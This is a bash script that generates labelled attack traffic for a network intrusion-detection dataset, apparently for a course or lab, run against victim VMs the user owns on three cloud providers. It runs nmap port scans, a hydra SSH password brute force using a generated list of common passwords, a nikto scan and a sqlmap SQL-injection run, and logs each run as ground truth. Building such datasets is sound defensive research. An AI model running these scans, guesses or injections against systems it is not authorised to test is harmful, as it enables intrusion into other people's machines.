#!/usr/bin/env bash
# Run from YOUR attacker VM, ONLY against the three victim VMs you created yourselves.
# Every run is appended to attack_schedule.csv, which deploy/label_from_schedule.py uses as ground truth.
#
# IMPORTANT - cloud provider rules:
#   * AWS, Azure and GCP allow security testing of your OWN resources, but NOT denial-of-service /
#     flooding tests (AWS requires a pre-approved DDoS-simulation partner). So this script runs only
#     low-rate Recon, BruteForce and WebExploit traffic. DoS behaviour is covered by the benchmark datasets.
#   * Never point this at any IP you do not own.
#
# usage: VICTIMS="aws_pub:aws_priv azure_pub:azure_priv gcp_pub:gcp_priv" bash run_attacks.sh
set -euo pipefail
: "${VICTIMS:?set VICTIMS=\"pub:priv pub:priv ...\"}"
ME=$(curl -s ifconfig.me)
SCHED=attack_schedule.csv
[ -f $SCHED ] || echo "start_utc,end_utc,attacker_ip,victim_ip,class" > $SCHED
sudo apt-get install -y nmap hydra sqlmap nikto >/dev/null

log() { echo "$1,$2,$ME,$3,$4" >> $SCHED; }
now() { date -u +%Y-%m-%dT%H:%M:%S; }

for v in $VICTIMS; do
  PUB=${v%%:*}; PRIV=${v##*:}
  # Flow logs record the victim's PRIVATE address as destination of inbound NATed traffic.
  t0=$(now); sudo nmap -sS -T3 -p 1-2000 "$PUB" >/dev/null; sudo nmap -sV -T3 --top-ports 200 "$PUB" >/dev/null; t1=$(now)
  log "$t0" "$t1" "$PRIV" Recon
  sleep 120                                                   # benign gap
  [ -f guesses.txt ] || { for w in admin password letmein welcome qwerty dragon monkey; do for n in "" 1 12 123 2024 2025 2026 !; do echo "$w$n"; done; done > guesses.txt; }
  t0=$(now); timeout 600 hydra -l labuser -P guesses.txt -t 4 -W 1 ssh://"$PUB" >/dev/null 2>&1 || true; t1=$(now)
  log "$t0" "$t1" "$PRIV" BruteForce
  sleep 120
  t0=$(now)
  nikto -h "http://$PUB" -maxtime 300 >/dev/null 2>&1 || true
  sqlmap -u "http://$PUB/vulnerabilities/sqli/?id=1&Submit=Submit" --batch --level 2 --time-sec 1 >/dev/null 2>&1 || true
  t1=$(now)
  log "$t0" "$t1" "$PRIV" WebExploit
  sleep 120
done
echo "done - schedule in $SCHED"
